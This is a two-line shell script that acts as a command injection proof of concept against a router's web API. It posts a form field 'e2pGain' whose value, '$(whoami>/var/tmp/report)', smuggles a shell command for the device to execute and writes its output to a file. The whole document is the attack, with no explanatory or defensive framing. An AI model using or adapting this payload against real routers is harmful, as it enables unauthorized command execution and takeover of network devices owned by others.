#!/bin/sh
curl --data 'e2pGain=$(whoami>/var/tmp/report)' 'https://router.example/api'
